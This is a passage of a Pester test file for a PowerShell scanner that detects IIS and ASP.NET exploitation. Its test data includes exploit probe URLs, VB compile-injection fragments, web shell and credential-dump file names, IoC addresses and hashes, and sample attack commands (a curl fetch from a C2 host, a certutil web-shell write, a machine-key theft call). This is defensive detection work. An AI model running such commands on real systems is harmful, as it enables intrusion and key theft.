                $f = New-RangeLog @('2026-12-10 10:00:00 10.0.0.5 GET /iisstart.png - 443 203.0.113.9 - bytes=1150-,4096- 206 0 0 3') ($RangeHdr.Replace('cs(Range)', 'RangeHdr'))
                Invoke-IisLogScan -Files @($f) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
                @($Captured | Where-Object { $_.RuleId -eq 'NEM-HTTP-009' -and $_.Severity -eq 'Medium' }).Count | Should -Be 1
            } finally { $script:ConfigLogFields = $saved }
        }
        It 'reads a bare Range field' {
            $f = New-RangeLog @('2026-12-10 10:00:00 10.0.0.5 GET /iisstart.png - 443 203.0.113.9 - bytes=1150-,4096- 206 0 0 3') ($RangeHdr.Replace('cs(Range)', 'Range'))
            Invoke-IisLogScan -Files @($f) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            @($Captured | Where-Object { $_.RuleId -eq 'NEM-HTTP-009' -and $_.Severity -eq 'Medium' }).Count | Should -Be 1
        }
        It 'shows the time the server took in the rule detail' {
            $f = New-RangeLog @('2026-12-10 10:00:00 10.0.0.5 GET /WinSxS/x/default.aspx %23If%20P=0 443 203.0.113.9 - - 200 0 0 1234')
            Invoke-IisLogScan -Files @($f) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            @($Captured | Where-Object RuleId -eq 'NEM-HTTP-001')[0].Detail | Should -BeLike '* in 1234 ms *'
        }
    }

    Context 'log patterns' {
        It 'reports the request path <Url> (Lupovis): <Hit>' -ForEach @(
            @{ Url = ' /nms_probe_48213.aspx - '; Hit = $true }
            @{ Url = ' /nms_scheme_123456.aspx - '; Hit = $true }
            @{ Url = ' / nms4821 '; Hit = $true }
            @{ Url = ' /?nms4821 '; Hit = $true }
            @{ Url = ' /NMSPLANT7f3k2.txt - '; Hit = $true }
            @{ Url = ' /nms_probe_12.aspx - '; Hit = $false }
            @{ Url = ' /app/ nms4821 '; Hit = $false }
            @{ Url = ' / nms48210 '; Hit = $false }
            @{ Url = ' / id=nms4821 '; Hit = $false }
        ) {
            $LogPatterns['Exploit probe path (Lupovis)'].Rx | Should -Not -BeNullOrEmpty
            $Url -match $LogPatterns['Exploit probe path (Lupovis)'].Rx | Should -Be $Hit
        }
        It 'matches the conditional-compile statement in <Url>: <Hit>' -ForEach @(
            @{ Url = ' /x.aspx p=%23End%20ExternalSource '; Hit = $true }
            @{ Url = ' /x.aspx p=%23End+ExternalSource '; Hit = $true }
            @{ Url = ' /x.aspx p=%23EndIf '; Hit = $true }
            @{ Url = ' /x.aspx p=%23End%20If '; Hit = $true }
            @{ Url = ' /x.aspx p=%23ExternalSource( '; Hit = $true }
            @{ Url = ' /x.aspx p=%23Endpoint '; Hit = $false }
            @{ Url = ' /x.aspx p=%23End '; Hit = $false }
            @{ Url = ' /page.aspx#Ifrit '; Hit = $false }
        ) {
            $Url -match $LogPatterns['VB conditional compile in the URL'].Rx | Should -Be $Hit
        }
        It 'reports the shell request <Url> (SentinelOne): <Hit>' -ForEach @(
            @{ Url = ' /owa/auth/Core_v12.aspx - '; Hit = $true }
            @{ Url = ' /fm_3fa9c1.aspx - '; Hit = $true }
            @{ Url = ' /sso-status.aspx - '; Hit = $true }
            @{ Url = ' /core.aspx - '; Hit = $false }
            @{ Url = ' /fm_x.aspx - '; Hit = $false }
        ) {
            $Url -match $LogPatterns['Reported web shell request (single vendor)'].Rx | Should -Be $Hit
        }
        It 'passes the IIS2Bleed lines through the pre-check: <Line>' -ForEach @(
            @{ Line = '2026-12-10 10:00:00 10.0.0.5 GET /iisstart.png - 443 203.0.113.9 - bytes=1150-,4096- 206 0 0 3' }
            @{ Line = '2026-12-10 10:00:00 10.0.0.5 GET /iisstart.png - 443 203.0.113.9 iis2bleed-audit/2.0 - 200 0 0 3' }
        ) {
            @($PrefilterLineRx | Where-Object { $_.IsMatch($Line) }).Count | Should -BeGreaterThan 0
        }
    }

    Context 'host markers and names' {
        It 'rates the single-vendor command marker in <Text> Medium (from the web process: <Web>)' -ForEach @(
            @{ Text = 'cmd /c echo ARTEX-AVK-START'; Web = $true; Conf = 'Moderate' }
            @{ Text = 'certreq.exe -new x NEMB1 header'; Web = $false; Conf = 'Low' }
            @{ Text = 'powershell -f massdeploy2.ps1 # MASSDEPLOY2'; Web = $false; Conf = 'Low' }
            @{ Text = 'echo NMSRV12|host|user'; Web = $true; Conf = 'Moderate' }
            @{ Text = 'curl http://198.51.100.7/c2.ashx?op=getbuild'; Web = $true; Conf = 'Moderate' }
            @{ Text = 'netsh http add urlacl url=http://+:80/Temporary_Listen_Addresses/ user=Everyone'; Web = $false; Conf = 'Low' }
        ) {
            $r = Get-CommandRuleMatch $Text $Web
            $r.RuleId | Should -Be 'NEM-CMD-001'
            $r.Severity | Should -Be 'Medium'
            $r.Confidence | Should -Be $Conf
            Test-CmdIoc $Text | Should -BeFalse   # one vendor: never in the High list
        }
        It 'does not take <Text> for a marker' -ForEach @(
            @{ Text = 'echo NEMB10' }
            @{ Text = 'massdeploy.ps1' }
            @{ Text = 'xartex-avk-1' }
            @{ Text = 'echo NMSRV1' }
            @{ Text = 'curl http://x/c2.ashx?op=list' }
        ) {
            Get-CommandRuleMatch $Text $true | Should -BeNullOrEmpty
        }
        It 'keeps the High marker first when both are there' {
            (Get-CommandRuleMatch 'echo ARTEX-P5-OK NEMB1' $true).RuleId | Should -Be 'NEM-ARTEX-001'
        }
        # Lab: a script block that named a potato tool (a High IoC) and NMSRV12 came out as a High row with the id and the
        # Low confidence of the Medium rule. The more severe check must name the row.
        It 'names the row by the rule only when the rule is at least as severe (rule <RuleSev>, other check <Base>)' -ForEach @(
            @{ RuleSev = 'Medium'; Base = 'High'; Use = $false }
            @{ RuleSev = 'Medium'; Base = $null; Use = $true }
            @{ RuleSev = 'Medium'; Base = 'Medium'; Use = $true }
            @{ RuleSev = 'High'; Base = 'High'; Use = $true }
            @{ RuleSev = 'High'; Base = 'Medium'; Use = $true }
        ) {
            $rule = New-RuleMatch 'NEM-CMD-001' 'test' $RuleSev 'Low' @('nmsrv12')
            $picked = Select-CommandRule $rule $Base
            if ($Use) { $picked.RuleId | Should -Be 'NEM-CMD-001' } else { $picked | Should -BeNullOrEmpty }
        }
        It 'picks nothing without a rule' { Select-CommandRule $null 'High' | Should -BeNullOrEmpty }
        It 'uses that choice for process events and script blocks' {
            ([regex]::Matches($Source, 'Select-CommandRule \$rule ')).Count | Should -Be 2
            $Source | Should -Not -Match 'Get-HigherSeverity \$\(if \(\$ioc\)'
        }
        It 'rates the Temp file <Name> Medium (one vendor)' -ForEach @(
            @{ Name = 'machinekey-dump.ps1' }, @{ Name = 'machinekey-all.bin' }, @{ Name = 'machinekeys.json' }, @{ Name = 'get-machinekey.exe' }
            @{ Name = 'york-potato.bin' }, @{ Name = 'SigmaPotato.bin' }, @{ Name = 'deadpotato.bin' }, @{ Name = 'GoEfsPotato-admin.exe' }
            @{ Name = 'PrintNotifyCustom.cs' }, @{ Name = 'potato-stage.ok' }, @{ Name = 'potato-stage.err' }
            @{ Name = 'rdweb-clean-observe-0a1b2c3d4e5f-1765900000.txt' }, @{ Name = 'nem-rat-bundle-0123456789abcdef0123456789abcdef.enc' }
            @{ Name = 'mk.exe' }, @{ Name = 'mk.bat' }, @{ Name = 'mimikatz.exe.b64' }, @{ Name = 'ch.exe' }, @{ Name = 'ar.ps1' }
            @{ Name = 'mshlpda32.dll' }, @{ Name = 'MicrosoftUpdateDaemon.exe' }, @{ Name = 'sv3a1f.exe' }, @{ Name = 'SvcTelemetry.exe' }, @{ Name = 'SvcTelemetry.dll' }
            @{ Name = 'PhotoFrame.scr' }, @{ Name = 'wscript-host.cmd' }, @{ Name = 'nmsk7pq2x.txt' }, @{ Name = 'o1234abcd' }, @{ Name = 'o1234abcde' }
        ) {
            $Name -match $TempNameMediumRx | Should -BeTrue
            $Name -match $TempNameRegex | Should -BeFalse
        }
        It 'does not rate the Temp file <Name>' -ForEach @(
            @{ Name = 'mk.exe.config' }, @{ Name = 'machinekey.txt' }, @{ Name = 'sv3a1f9.exe' }, @{ Name = 'o1234abc' }, @{ Name = 'o1234abcdx' }, @{ Name = 'nms12.txt' }
        ) {
            $Name -match $TempNameMediumRx | Should -BeFalse
        }
        It 'knows the drop path <Path>: <Hit>' -ForEach @(
            @{ Path = 'C:\Windows\Temp\nem-rat-staging-0123456789abcdef0123456789abcdef'; Hit = $true }
            @{ Path = 'C:\Windows\Temp\nem-rat-staging-0123456789abcdef0123456789abcdef\hpdiags.exe'; Hit = $true }
            @{ Path = 'C:\Users\Public\Music\AppVShNotify.exe'; Hit = $true }
            @{ Path = 'C:\Users\Public\Music\sspicli.dll'; Hit = $true }
            @{ Path = 'C:\Users\Public\Downloads\JRService.exe'; Hit = $true }
            @{ Path = 'C:\Users\Public\Downloads\JRTools.dll'; Hit = $true }
            @{ Path = 'C:\ProgramData\psl.exe'; Hit = $true }
            @{ Path = 'C:\ProgramData\libpsl-5.dll'; Hit = $true }
            @{ Path = 'C:\Users\Public\Libraries\runtime.dll'; Hit = $true }
            @{ Path = 'C:\ProgramData\ag834_chisel.exe'; Hit = $true }
            @{ Path = 'C:\ProgramData\w\wl.exe'; Hit = $true }
            @{ Path = 'C:\ProgramData\w\pc_stage.log'; Hit = $true }
            @{ Path = 'C:\ProgramData\Microsoft\Windows\Caches\WUHealth\layera.ps1'; Hit = $true }
            @{ Path = 'C:\ProgramData\clever.exe'; Hit = $true }
            @{ Path = 'C:\ProgramData\mk.stdout'; Hit = $true }
            @{ Path = 'C:\ProgramData\a.bat'; Hit = $true }
            @{ Path = 'C:\ProgramData\a.b64'; Hit = $true }
            @{ Path = 'C:\ProgramData\MinerMonitor'; Hit = $true }
            @{ Path = 'C:\ProgramData\MinerMonitor\agent.js'; Hit = $true }
            @{ Path = 'C:\Program Files\MinerMonitor'; Hit = $false }
            @{ Path = 'C:\ProgramData\a.log'; Hit = $false }
            @{ Path = 'C:\Windows\System32\sspicli.dll'; Hit = $false }
            @{ Path = 'C:\ProgramData\Vendor\psl.exe'; Hit = $false }
        ) {
            $r = Get-DropArtifact $Path
            [bool]$r | Should -Be $Hit
            if ($Hit) { $r.Sev | Should -Be 'Medium' }
        }
        It 'rates the web-root file name <Name>: <Hit>' -ForEach @(
            @{ Name = 'iisstart.aspx'; Hit = $true }, @{ Name = 'cache.aspx'; Hit = $true }, @{ Name = 'cache.aspx.bak-nm'; Hit = $true }
            @{ Name = 'NMSPLANT7f3k2.txt'; Hit = $true }, @{ Name = 's_sam.txt'; Hit = $true }, @{ Name = 's_sec.txt'; Hit = $true }, @{ Name = 's_sys.txt'; Hit = $true }
            @{ Name = 'iisstart.htm'; Hit = $false }, @{ Name = 'mycache.aspx'; Hit = $false }, @{ Name = 'NMSPLANT.txt'; Hit = $false }, @{ Name = 's_sam.bak'; Hit = $false }
        ) {
            $WebFileNameMediumRx | Should -Not -BeNullOrEmpty
            $Name -match $WebFileNameMediumRx | Should -Be $Hit
        }
        It 'knows the shell name <Name> (SentinelOne): <Hit>' -ForEach @(
            @{ Name = 'Core_v12.aspx'; Hit = $true }, @{ Name = 'fm_3fa9c1.aspx'; Hit = $true }, @{ Name = 'sso-status.aspx'; Hit = $true }
            @{ Name = 'core.aspx'; Hit = $false }, @{ Name = 'fm_x.aspx'; Hit = $false }, @{ Name = 'sso-status.aspx.cs'; Hit = $false }
        ) {
            $Name -match $ReportedShellNameRx | Should -Be $Hit
        }
        It 'rates the task <Name> Medium (one vendor)' -ForEach @(@{ Name = '\chp' }, @{ Name = '\upjob' }) {
            Get-IocTaskSeverity $Name | Should -Be 'Medium'
        }
        It 'rates the account <Name> as <Sev>' -ForEach @(
            @{ Name = 'svc_iis01'; Sev = 'High' }, @{ Name = 'nmsadm'; Sev = 'High' }, @{ Name = 'svc32'; Sev = 'High' }
            @{ Name = 'WsUsUpd'; Sev = 'Medium' }, @{ Name = 'wsusupd'; Sev = 'Medium' }, @{ Name = 'svcprobe1'; Sev = 'Medium' }
            @{ Name = 'WsUsUpdate'; Sev = $null }, @{ Name = 'svcprobe12'; Sev = $null }, @{ Name = 'Administrator'; Sev = $null }
        ) {
            Get-AttackerAccountSeverity $Name | Should -Be $Sev
        }
        It 'recognises a domain administrator group by SID or name: <Sid> <Name> is <Hit>' -ForEach @(
            @{ Sid = 'S-1-5-21-1-2-3-512'; Name = 'Admins du domaine'; Hit = $true }   # a translated name
            @{ Sid = 'S-1-5-21-1-2-3-519'; Name = ''; Hit = $true }
            @{ Sid = 'S-1-5-21-1-2-3-518'; Name = ''; Hit = $true }
            @{ Sid = ''; Name = 'Enterprise Admins'; Hit = $true }
            @{ Sid = 'S-1-5-21-1-2-3-513'; Name = 'Domain Users'; Hit = $false }
            @{ Sid = 'S-1-5-21-1-2-3-1512'; Name = 'Web Admins'; Hit = $false }
            @{ Sid = 'S-1-5-32-544'; Name = 'Administrators'; Hit = $false }
        ) {
            Test-DomainAdminGroup $Sid $Name | Should -Be $Hit
        }
        It 'rates the DSHBackdoor start-up value <Value> as <Sev> (Threatray)' -ForEach @(
            @{ Value = 'C:\Users\a\AppData\Roaming\PhotoFrame.scr'; Sev = 'Medium' }
            @{ Value = 'wscript-host.cmd'; Sev = 'Medium' }
            @{ Value = '"C:\x\wscript-host.cmd"'; Sev = 'Medium' }
            @{ Value = 'C:\Windows\system32\scrnsave.scr'; Sev = 'Info' }
            @{ Value = 'C:\x\myPhotoFrame.scr'; Sev = 'Info' }
            @{ Value = ''; Sev = $null }
        ) {
            Get-DshValueRating $Value | Should -Be $Sev
        }
        It 'rates the AppInit_DLLs value <Value> as <Sev> (Lupovis)' -ForEach @(
            @{ Value = 'C:\Windows\Temp\SvcTelemetry.dll'; Sev = 'Medium' }
            @{ Value = 'C:\ProgramData\x\a.dll'; Sev = 'Medium' }
            @{ Value = 'C:\Users\Public\a.dll'; Sev = 'Medium' }
            @{ Value = 'C:\Users\svc\AppData\Local\Temp\a.dll'; Sev = 'Medium' }
            @{ Value = 'C:\PROGRA~1\Vendor\hook.dll'; Sev = 'Info' }
            @{ Value = ''; Sev = $null }
            @{ Value = ' '; Sev = $null }
        ) {
            Get-AppInitRating $Value | Should -Be $Sev
        }
        It 'reads the NemMod assembly name (Arctic Wolf)' {
            $p = Join-Path $TestDrive 'ns2.dll'
            Copy-Item -LiteralPath ([psobject].Assembly.Location) -Destination $p
            Test-NemModAssembly $p | Should -BeFalse
            $saved = $script:NemModAssemblyName
            try {
                $script:NemModAssemblyName = 'System.Management.Automation'
                Test-NemModAssembly $p | Should -BeTrue
            } finally { $script:NemModAssemblyName = $saved }
            $script:NemModAssemblyName | Should -Be 'NemMod'
            $t = Join-Path $TestDrive 'plain.dll'; Set-Content -LiteralPath $t -Value 'not an assembly'
            Test-NemModAssembly $t | Should -BeFalse
        }
        It 'treats the logged header <Name> as <Side>' -ForEach @(
            @{ Name = 'cs(X-Nem)'; Side = 'Request' }, @{ Name = 'cs(X-Q)'; Side = 'Request' }, @{ Name = 'cs(X-C2-Key)'; Side = 'Request' }
            @{ Name = 'sc(X-Nms-O7)'; Side = 'Response' }, @{ Name = 'sc(X-Nms-O11)'; Side = 'Response' }, @{ Name = 'sc(X-Nms-F1)'; Side = 'Response' }
            @{ Name = 'sc(X-Nonce)'; Side = $null }, @{ Name = 'cs(X-Tok)'; Side = $null }
        ) {
            Get-ImplantFieldSide $Name | Should -Be $Side
        }
        It 'rates a match of the genuine Zoom file by its folder: <Path> is <Sev> (N-able)' -ForEach @(
            @{ Path = 'C:\Windows\Temp\W123\zoom.exe'; Sev = 'High' }
            @{ Path = 'C:\Users\web\AppData\Local\Temp\W9\zoom.exe'; Sev = 'High' }
            @{ Path = 'C:\Windows\SystemTemp\W9\zoom.exe'; Sev = 'High' }
            @{ Path = 'C:\Program Files\Zoom\bin\zoom.exe'; Sev = 'Medium' }
            @{ Path = 'C:\ProgramData\zoom.exe'; Sev = 'Medium' }
        ) {
            Get-HashMatchSeverity '9783cdd475c54ec21a035b5035c80329fa14be830c71c7c133de06ed98ad86d8' $Path | Should -Be $Sev
        }
        It 'keeps every other hash match High wherever it is' {
            Get-HashMatchSeverity '187589387605f7975f2c7bd087e9af4d9599c9e8071cb121c2070b17aa9bd753' 'C:\inetpub\wwwroot\bin\ns2.dll' | Should -Be 'High'
        }
    }

    Context 'catalogue' {
        It 'lists the first-hand indicators of the sixteenth pass' {
            foreach ($ip in '89.117.1.18', '2.56.122.244', '172.86.118.64', '91.213.189.7', '132.243.219.70', '104.245.174.100', '223.165.4.130') { $IocIPs | Should -Contain $ip; $SharedInfraIPs | Should -Not -Contain $ip }
            foreach ($ip in '82.223.0.171', '101.43.48.195', '188.166.101.170', '142.93.230.41', '106.36.197.238', '159.122.90.5', '176.123.6.128') { $IocIPs | Should -Contain $ip; $SharedInfraIPs | Should -Contain $ip }
            foreach ($d in 'yk.bjgdgn.com', 'cloudharborr.com', 'pub-9f713b44098e49fc88246a955a24dd58.r2.dev', 'ftalr-45-83-220-211.free.pinggy.net') { $IocDomains | Should -Contain $d }
            foreach ($h in '187589387605f7975f2c7bd087e9af4d9599c9e8071cb121c2070b17aa9bd753', '671d8c70f9ecdc6f87dd80a526bff7cc7a0d17ed31f164cf5fe4c52764c1d371',
                '6324a862350dda09217a62f19f42fdbcd727d7638c2ddaab42d35b79c74a2be5', '02e9e5b9a2a42de6e187bb0729368d0fd11682ca4e56be661137acbc9d7f2fe7') { $IocHashes.ContainsKey($h) | Should -BeTrue -Because $h }
        }
        It 'leaves out a vendor driver, victims used as scanners and a lower-confidence server' {
            $IocHashes.ContainsKey('5ab36c116767eaae53a466fbc2dae7cfd608ed77721f65e83312037fbd57c946') | Should -BeFalse
            foreach ($ip in '88.205.25.50', '51.83.223.106', '192.99.10.105', '51.75.134.203', '85.155.15.3') { $IocIPs | Should -Not -Contain $ip }
            foreach ($d in 'r2.dev', 'pinggy.net', 'free.pinggy.net') { $IocDomains | Should -Not -Contain $d }
        }
    }
}

Describe 'Release 2.14.0: exploit text in ASP.NET events, CVE-2026-105519 requests and other first-hand reports' {
    BeforeAll {
        # <Q> a curly quote, <LS> a line separator: put in at run time, so the file stays ASCII.
        function ConvertTo-Uni([string]$Text) { $Text.Replace('<Q>', [string][char]0x201D).Replace('<LS>', [string][char]0x2028).Replace('<FC>', [string][char]0xFF0C) }
        function New-AspNetEvent([string]$Message, [string[]]$Values = @()) {
            [pscustomobject]@{ Message = $Message; Properties = @($Values | ForEach-Object { [pscustomobject]@{ Value = $_ } }) }
        }
        $script:W3cHdr = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status'
        function New-W3cLog([string[]]$Lines) {
            $p = Join-Path $TestDrive ('w3c{0}.log' -f [guid]::NewGuid().ToString('N'))
            Set-Content -LiteralPath $p -Value (@($W3cHdr) + $Lines)
            Get-Item -LiteralPath $p
        }
    }
    BeforeEach { $Captured.Clear() }

    Context 'ASP.NET 1309 and 1310 events with exploit text (Patzke, Hayabusa, Seqrite)' {
        It 'finds exploit text in <Case>' -ForEach @(
            @{ Case = 'a curly quote, a comma and #Const'; Msg = 'Request path: /~/:<Q>,1)<LS>#Const P=1'; Want = '#Const' }
            @{ Case = 'End Sub and Shared Sub New'; Msg = 'Request path: /x/:<Q>,1)<LS>End Sub<LS>Shared Sub New'; Want = 'Shared Sub New' }
            @{ Case = 'a full-width comma'; Msg = 'Request path: /x/:<Q><FC>1)#If P=0'; Want = '#If' }
            @{ Case = 'a plain quote and a line separator'; Msg = 'Request path: /x/:",1)<LS>#EndIf'; Want = '#EndIf' }
            @{ Case = 'the percent-encoded form'; Msg = 'Request URL: http://h/x/:%E2%80%9D,1)%E2%80%A8%23Const%20P=1'; Want = '%23Const' }
            @{ Case = 'a compile error that quotes the code'; Msg = 'Event code: 3007 ... Source: Dim x = <Q>a<Q>,1)<LS>End Sub'; Want = 'End Sub' }
        ) {
            $m = @(Get-AspNetEventMarkers (ConvertTo-Uni $Msg))
            $m | Should -Contain $Want
        }
        It 'leaves alone <Case>' -ForEach @(
            @{ Case = 'VB words without a quote or line break'; Msg = 'Exception message: Compilation error. End Sub expected; #If without #End If.' }
            @{ Case = 'a curly quote and a comma without VB code'; Msg = 'Request path: /search/<Q>,a' }
            @{ Case = 'an ordinary unhandled exception'; Msg = 'Event code: 3005 Exception type: NullReferenceException Request path: /default.aspx' }
            @{ Case = 'an empty message'; Msg = '' }
        ) {
            Get-AspNetEventMarkers (ConvertTo-Uni $Msg) | Should -BeNullOrEmpty
        }
        It 'reads the client address from <Case>' -ForEach @(
            @{ Case = 'the English message'; Msg = "Request information:`r`n    User host address: 203.0.113.9`r`n"; Values = @('3005', '0', '12:30:45'); Ip = '203.0.113.9' }
            @{ Case = 'the event data of a translated message'; Msg = 'Adresse des Benutzerhosts: 198.51.100.4'; Values = @('3005', 'Ein Ausnahmefehler', '0', '4.0', '12:30:45', '198.51.100.4', 'False'); Ip = '198.51.100.4' }
            @{ Case = 'an IPv6 address in the event data'; Msg = 'x'; Values = @('3007', '2001:db8::5', 'True'); Ip = '2001:db8::5' }
            @{ Case = 'an event without an address'; Msg = 'x'; Values = @('3005', '0', '3005', '12:30:45', '1.2'); Ip = '' }
            @{ Case = 'an English message with an empty address line'; Msg = "Request information:`r`n    User host address: `r`n    User: `r`n    Is authenticated: False`r`n"; Values = @('3005', '', 'False'); Ip = '' }
        ) {
            "$(Get-AspNetEventClientIp (New-AspNetEvent $Msg $Values))" | Should -Be $Ip
        }
        It 'reads the client address of every ASP.NET event with that helper' {
            # an own "User host address:\s*" match would take the next line's label when the address is empty
            $Source | Should -Not -Match 'User host address:\\s\*'
        }
        It 'rates the events Medium as an attempt and says what an event does not show (<Id>)' -ForEach @(
            @{ Id = 1309; Words = '*ASP.NET stopped*' }
            @{ Id = 1310; Words = '*reached the page compiler*' }
        ) {
            $rows = @([pscustomobject]@{ Id = $Id; Time = [datetime]'2026-12-20 10:00:00'; Ip = '203.0.113.9'; Markers = @('#Const') }
                [pscustomobject]@{ Id = $Id; Time = [datetime]'2026-12-21 10:00:00'; Ip = '203.0.113.9'; Markers = @('End Sub') })
            Add-AspNetExploitEventFindings $rows
            $Captured.Count | Should -Be 1
            $Captured[0].Check | Should -Be "ASP.NET event with exploit text ($Id)"
            $Captured[0].Severity | Should -Be 'Medium'
            $Captured[0].EvidenceType | Should -Be 'ExploitationAttempt'
            $Captured[0].RuleId | Should -Be 'NEM-APP-001'
            $Captured[0].Detail | Should -BeLike $Words
            $Captured[0].Detail | Should -BeLike '*2 event(s)*203.0.113.9*'
            $Captured[0].Detail | Should -BeLike '*no Application event*'
            Test-ProbeRow $Captured[0] | Should -BeTrue
        }
        It 'names a listed address' {
            Add-AspNetExploitEventFindings @([pscustomobject]@{ Id = 1309; Time = [datetime]'2026-12-20'; Ip = $IocIPs[0]; Markers = @('#If') })
            $Captured[0].Detail | Should -BeLike "*listed: $($IocIPs[0])*"
        }
        It 'reads both events once, keeps the gadget and traversal checks on 1309, and counts the first event as an attempt' {
            $Source | Should -Match "Get-Evt -LogName 'Application' -Id 1309, 1310"
            $Source | Should -Match 'Add-AspNetExploitEventFindings'
            $Source | Should -Match '\$attemptTimes = @\(.*\$appFirst'
        }
        It 'says on the traversal error that a successful exploit left no Application event' {
            $Source | Should -Match "'ASP.NET traversal error \(1309\)' 'Medium' .*no Application event"
        }
    }

    Context 'CVE-2026-105519 request shape (NEM-HTTP-013; Microsoft, Dalili)' {
        It 'fires on <Case>' -ForEach @(
            @{ Case = 'Microsoft''s example'; Stem = '/app/secret/h.ashx/x/..'; Query = '\..\x\WebResource.axd?id=7'; Ind = 'webresource-axd' }
            @{ Case = 'the cookieless marker after the query mark'; Stem = '/x/..'; Query = '/../(A())/y.aspx'; Ind = 'cookieless' }
            @{ Case = 'the percent-encoded form'; Stem = '/x/%2e%2e'; Query = '%5c%2e%2e%5cy'; Ind = 'dot-segments-around-query' }
        ) {
            $m = @(Invoke-NemRules ([pscustomobject]@{ UriStem = $Stem; UriQuery = $Query }) | Where-Object RuleId -eq 'NEM-HTTP-013')
            $m.Count | Should -Be 1
            $m[0].Severity | Should -Be 'Medium'
            $m[0].EvidenceType | Should -Be 'ExploitationAttempt'
            $m[0].Title | Should -BeLike '*CVE-2026-105519*patch*'
            $m[0].MatchedIndicators | Should -Contain $Ind
        }
        It 'leaves alone <Case>' -ForEach @(
            @{ Case = 'a dot segment without a query'; Stem = '/x/..'; Query = 'id=1' }
            @{ Case = 'a dot segment only in the query'; Stem = '/a/b.aspx'; Query = '../x' }
            @{ Case = 'an ordinary page'; Stem = '/WebResource.axd'; Query = 'd=abc&t=1' }
        ) {
            @(Invoke-NemRules ([pscustomobject]@{ UriStem = $Stem; UriQuery = $Query }) | Where-Object RuleId -eq 'NEM-HTTP-013').Count | Should -Be 0
        }
        It 'is not a NemesIIS attempt: the .NET fix does not close it' {
            Test-ProbeRow ([pscustomobject]@{ Check = 'IIS rule NEM-HTTP-013: x'; EvidenceType = 'ExploitationAttempt'; Severity = 'Medium' }) | Should -BeFalse
            $script:LogAttempts = 0; $script:FirstAttemptUtc = $null
            [void](Invoke-IisLogScan -Files @(New-W3cLog @('2026-12-20 10:00:00 10.0.0.5 GET /app/h.ashx/x/.. \..\x\WebResource.axd?id=7 443 203.0.113.9 - 200 0 0')) -Since ([datetime]'2026-12-01') -Staged @())
            @($Captured | Where-Object RuleId -eq 'NEM-HTTP-013').Count | Should -Be 1
            $script:LogAttempts | Should -Be 0
            $script:FirstAttemptUtc | Should -BeNullOrEmpty
        }
    }

    Context 'machine-key theft and Exchange key pages (Guardz, HoneyLabs)' {
        It 'treats MachineKeySection in a command as key theft' {
            $cl = 'powershell -c "[System.Web.Configuration.MachineKeySection].GetMethod(''x'', 40)"'
            Test-CmdIoc $cl | Should -BeTrue
            $cl -match $Harvest['ASP.NET machine keys'] | Should -BeTrue
            'GetType("System.Web.Configuration.MachineKeySection")' -match $ShellCodeRx | Should -BeTrue
        }
        It 'rates the web-root file name <Name>: <Hit>' -ForEach @(
            @{ Name = 'GetMachineKey.aspx'; Hit = $true }, @{ Name = 'aspnet_owa_auth.aspx'; Hit = $true }, @{ Name = 'w.tmp'; Hit = $true }
            @{ Name = 'MyGetMachineKey.aspx'; Hit = $false }, @{ Name = 'aspnet_owa_auth.aspx.cs'; Hit = $false }, @{ Name = 'w.tmp.bak'; Hit = $false }, @{ Name = 'ww.tmp'; Hit = $false }
        ) {
            $Name -match $WebFileNameMediumRx | Should -Be $Hit
        }
    }

    Context 'Temp files' {
        It 'rates the Temp file <Name> Medium (one vendor each)' -ForEach @(
            @{ Name = 'nemes_ews' }, @{ Name = 'svchost2.exe' }, @{ Name = 'ncl.b64' }, @{ Name = 'poc_nemesiis_rce.txt' }
        ) {
            $Name -match $TempNameMediumRx | Should -BeTrue
            $Name -match $TempNameRegex | Should -BeFalse
        }
        It 'does not rate the Temp file <Name>' -ForEach @(@{ Name = 'nemes_ews.bak' }, @{ Name = 'svchost2.exe.config' }, @{ Name = 'ncl.b64x' }, @{ Name = 'xncl.b64' }) {
            $Name -match $TempNameMediumRx | Should -BeFalse
        }
        It 'knows win.exe directly in a Temp folder: <Path> is <Hit> (Field Effect, HoneyLabs)' -ForEach @(
            @{ Path = 'C:\Windows\Temp\win.exe'; Hit = $true }
            @{ Path = 'C:\Windows\SystemTemp\win.exe'; Hit = $true }
            @{ Path = 'C:\Users\DefaultAppPool\AppData\Local\Temp\win.exe'; Hit = $true }
            @{ Path = 'C:\Windows\ServiceProfiles\NetworkService\AppData\Local\Temp\win.exe'; Hit = $true }
            @{ Path = 'C:\Windows\Temp\sub\win.exe'; Hit = $false }
            @{ Path = 'C:\Windows\Temp\mywin.exe'; Hit = $false }
            @{ Path = 'C:\Program Files\Vendor\win.exe'; Hit = $false }
        ) {
            $r = Get-DropArtifact $Path
            [bool]$r | Should -Be $Hit
            if ($Hit) { $r.Sev | Should -Be 'Medium'; $r.Note | Should -BeLike '*160.119.71.127*' }
        }
        It 'looks for win.exe in each Temp folder' {
            foreach ($g in '"$env:windir\Temp\win.exe"', '"$env:windir\SystemTemp\win.exe"', '"$env:SystemDrive\Users\*\AppData\Local\Temp\win.exe"', '"$env:windir\ServiceProfiles\*\AppData\Local\Temp\win.exe"') {
                $Source.Contains($g) | Should -BeTrue -Because $g
            }
        }
        It 'takes the o_<4 to 6>.txt output file (Guardz): <Name> is <Hit>' -ForEach @(
            @{ Name = 'o_ab12.txt'; Hit = $true }, @{ Name = 'o_abc12.txt'; Hit = $true }, @{ Name = 'o_abc123.txt'; Hit = $true }
            @{ Name = 'o_abc.txt'; Hit = $false }, @{ Name = 'o_abc1234.txt'; Hit = $false }
        ) {
            $Name -match $TempNameRegex | Should -Be $Hit
            " /$Name - " -match $LogPatterns['Command output read-back o_xxxxxx.txt'].Rx | Should -Be $Hit
        }
        It 'reads o_<4 to 6>.txt files for secrets too' {
            $Source.Contains('^(o_[A-Za-z0-9]{4,6}\.txt|o|e|') | Should -BeTrue
        }
    }

    Context 'command markers' {
        It 'rates the exploit check marker in <Text> Medium when the web server started it (NEM-CMD-002)' -ForEach @(
            @{ Text = 'cmd /c (echo PGh0 > C:\Windows\Temp\w.b64 && certutil -decode C:\Windows\Temp\w.b64 x.aspx && echo WRITE_OK) > C:\Windows\Temp\nemes_ews'; Ind = 'write_ok' }
            @{ Text = 'cmd /c echo f2i>"C:\inetpub\wwwroot\w.tmp" && if exist "C:\inetpub\wwwroot\w.tmp" echo WRITE_OK'; Ind = 'write_ok' }
            @{ Text = 'powershell -c "Set-Content C:\Windows\Temp\z.txt ZCANARY"'; Ind = 'zcanary' }
